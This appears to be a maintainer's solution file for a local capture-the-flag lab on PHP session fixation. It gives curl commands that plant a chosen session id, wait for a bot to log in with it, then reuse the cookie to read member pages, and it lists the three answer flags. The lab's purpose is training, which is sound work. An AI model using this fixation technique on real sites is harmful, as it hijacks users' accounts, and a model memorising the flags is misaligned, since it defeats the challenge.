# Maintainer notes

## Solution

``` bash
curl -s -d 'sid=fixation-sid-0123456789abcdef' http://127.0.0.1:8080/share
sleep 6
curl -s -b 'PHPSESSID=fixation-sid-0123456789abcdef' http://127.0.0.1:8080/members
curl -s -b 'PHPSESSID=fixation-sid-0123456789abcdef' http://127.0.0.1:8080/members/profile
curl -s -b 'PHPSESSID=fixation-sid-0123456789abcdef' http://127.0.0.1:8080/members/keys
```

-   `members-page`: `HACKIN{62ce797dfc41fbf9bb9df13b2ed61183}` on `/members`.
-   `profile-note`: `HACKIN{3ac1792e5cd237d001fa45f35ac9046b}` on `/members/profile`.
-   `shop-keys`: `HACKIN{f03073e647d684922e5b08b2aa8c2115}` on `/members/keys`.

The office's bot in `start.sh` signs in with each id in `/srv/data/inbox`. The
session keeps the id, because `session_regenerate_id` is not called.

## Security note

The passwords, ids, and tags are made up. The office's password is in the bot's
script, which is part of the lab. PHP's built-in server listens on 127.0.0.1 in
the container, with a read-only root filesystem, no capabilities, and no network
route. The defensive partner for this weakness is `advanced-php-members-area-001`.
